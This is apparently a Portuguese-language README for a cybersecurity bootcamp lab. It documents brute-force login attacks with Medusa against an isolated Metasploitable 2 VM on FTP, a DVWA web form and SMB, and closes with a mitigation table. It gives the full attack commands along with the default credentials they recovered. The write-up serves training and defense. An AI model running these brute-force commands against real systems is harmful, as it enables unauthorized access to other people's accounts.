# Simulando Ataque de Brute Force com Medusa + Kali Linux

> Desafio prático do **Bootcamp AWS Cybersecurity (DIO)** — ambiente controlado: Kali Linux (atacante) + Metasploitable 2 (alvo) em rede Host-Only no VirtualBox.

---

## 🎯 Objetivos
- [x] Configurar duas VMs (Kali + Metasploitable 2) em rede isolada
- [x] Executar ataques de força bruta com **Medusa** contra:
  - FTP (porta 21)
  - DVWA (formulário web HTTP, porta 80)
  - SMB (porta 445) com enumeração de usuários
- [x] Documentar wordlists, comandos, evidências e mitigações

---

## 🛠️ Ambiente
| Componente | Versão / Detalhes |
|------------|-------------------|
| Atacante   | Debian 13 (Kali tools) / Kali Linux VM |
| Alvo       | Metasploitable 2 (Linux 2.6.x) |
| Rede       | VirtualBox Host-Only (`vboxnet0`, 192.168.56.0/24) |
| Ferramenta | Medusa 2.x |
| Wordlists  | `users.txt`, `passes.txt` (comuns/fracas) |

---

## ⚔️ Ataques Executados

### 1. FTP (vsftpd 2.3.4)
```bash
medusa -h 192.168.56.102 -U users.txt -P passes.txt -M ftp
```
**Resultado:** credencial válida encontrada → `msfadmin:msfadmin`  
**Evidência:** ![FTP](images/ftp-sucesso.png)

### 2. DVWA (Damn Vulnerable Web App)
```bash
medusa -h 192.168.56.102 -U users.txt -P passes.txt -M http-form-post \
  "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:S=Welcome"
```
**Resultado:** login bem-sucedido com `admin:password`  
**Evidência:** ![DVWA](images/dvwa-sucesso.png)

### 3. SMB (Samba 3.x) + Enumeração
```bash
nmap -p 445 --script smb-enum-users 192.168.56.102
medusa -h 192.168.56.102 -U users.txt -P passes.txt -M smbnt
```
**Resultado:** acesso SMB com `msfadmin:msfadmin`  
**Evidência:** ![SMB](images/smb-sucesso.png)

---

## 🛡️ Mitigações Recomendadas
| Vetor | Medida |
|-------|--------|
| FTP | Desativar FTP ou migrar para SFTP/FTPS; fail2ban + rate-limit; contas de serviço com chaves |
| Web (DVWA) | MFA; CAPTCHA/honeypot no login; lockout progressivo; WAF; hashing forte (bcrypt/argon2) |
| SMB | Desativar SMBv1; assinatura SMB obrigatória; GPO "RestrictAnonymous=2"; senhas longas/complexas + lockout |
| Geral | Monitoramento de auth logs (SIEM); alerta em múltiplas falhas; segmentação de rede; princ. menor privilégio |

---

## 📁 Estrutura do Repositório
```
.
├── README.md
├── wordlists/
│   ├── users.txt
│   └── passes.txt
├── scripts/
│   └── run-attacks.sh
└── images/
    ├── ftp-sucesso.png
    ├── dvwa-sucesso.png
    ├── smb-sucesso.png
    ├── ConfigRedeKali.png
    ├── ConfigRedeMeta2.png
    ├── IP+Ping+Nmap.png
    ├── Medusa+Wordlist.png
    └── VirtualBox.png
```

---

## 📚 Referências
- [Medusa Manual](http://foofus.net/goons/jmk/medusa/medusa.html)
- [Metasploitable 2](https://sourceforge.net/projects/metasploitable/files/Metasploitable2/)
- [DVWA](http://www.dvwa.co.uk/)
- [MITRE ATT&CK T1110 - Brute Force](https://attack.mitre.org/techniques/T1110/)

---

**Autor:** ingridfragati  
**Bootcamp:** DIO — AWS Cybersecurity  
**Data:** Dez/2026